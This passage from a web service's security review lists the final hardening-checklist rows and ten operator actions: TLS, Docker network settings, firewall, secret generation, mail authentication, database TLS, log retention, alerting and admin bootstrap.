| Secure config (11.17) | JSON logs, `pretty_backtrace: false`, `enable_logging: false`, no auto-migrate/truncate/recreate/flush, `mailer.stub` absent, scheduler once in `worker` | `config/production.yaml`; `production_yaml_enforces_json_logging_and_safe_flags` test |
| Dependencies (11.16) | `cargo audit`: 471 crates, 0 vulnerabilities, 1 allowed unmaintained warning (RUSTSEC-2024-0449, transitive via loco-rs); `cargo deny check`: advisories, bans, licenses, sources ok; `Cargo.lock` committed; builds `--locked` | run on 2026-11-14 |

## Operator actions (cannot be fixed in the repo)

1. **TLS certificate:** mount a real certificate and key (or ACME) into `proxy`. Decide on HSTS `preload` only after the domain is stable.
2. **Docker daemon and VM network (SEC-04):**
   - Prefer `"userland-proxy": false`, and keep `iptables`/`ip6tables` enabled, or give the compose network IPv6.
   - From two external hosts, over IPv4 and IPv6, confirm that the access log shows the real addresses, that `/_ping` returns 403, and that the 429 buckets are separate.
   - Behind a load balancer, add `set_real_ip_from`.
3. **VM firewall:** open only 80/443 (and SSH from an admin range). Postgres, Mailpit and the api port must never be reachable from outside.
4. **Secrets:** generate with `openssl rand -base64 64` (JWT) and `-hex 32` or more (unsubscribe, DB passwords). Inject them from a secret manager rather than a long-lived env file on disk, and restrict the `docker` group (it can read env through `docker inspect`). Never set `ALLOW_INSECURE_LOCAL_TRANSPORT` in production.
5. **Mail:**
   - Move SES out of the sandbox and choose the region and quota (Q16).
   - Publish SPF, DKIM and DMARC records for `MAIL_DOMAIN`.
   - Add one-click `List-Unsubscribe` (Q15) before bulk sending.
   - Watch bounce and complaint rates (relevant to SEC-03 and SEC-12 abuse).
6. **Managed Postgres (if used):** `sslmode=verify-full` with the provider CA, private networking only, automated backups with PITR, encryption at rest.
7. **Logs:** treat application logs as PII (user pids, User-Agent, query strings until SEC-06 is fixed). Restrict access, set retention, and make the pipeline tolerate non-JSON lines.
8. **Alerting:** alert on bursts of 5xx/`server_panic`, on 429 rates, and on sustained `invalid_credentials`. Watch for registration spikes (CAPTCHA is deferred, Q17).
9. **Capacity:** re-measure Argon2 timing and run the k6 suite on the target VM (`docs/load-test-report.md`). Size `mem_limit` from the results (SEC-08).
10. **Bootstrap:** create the first admin with `task create_admin` out of band. Rotate the local stack's throwaway secrets if `deploy/.env.prod.local` is ever copied to a server.
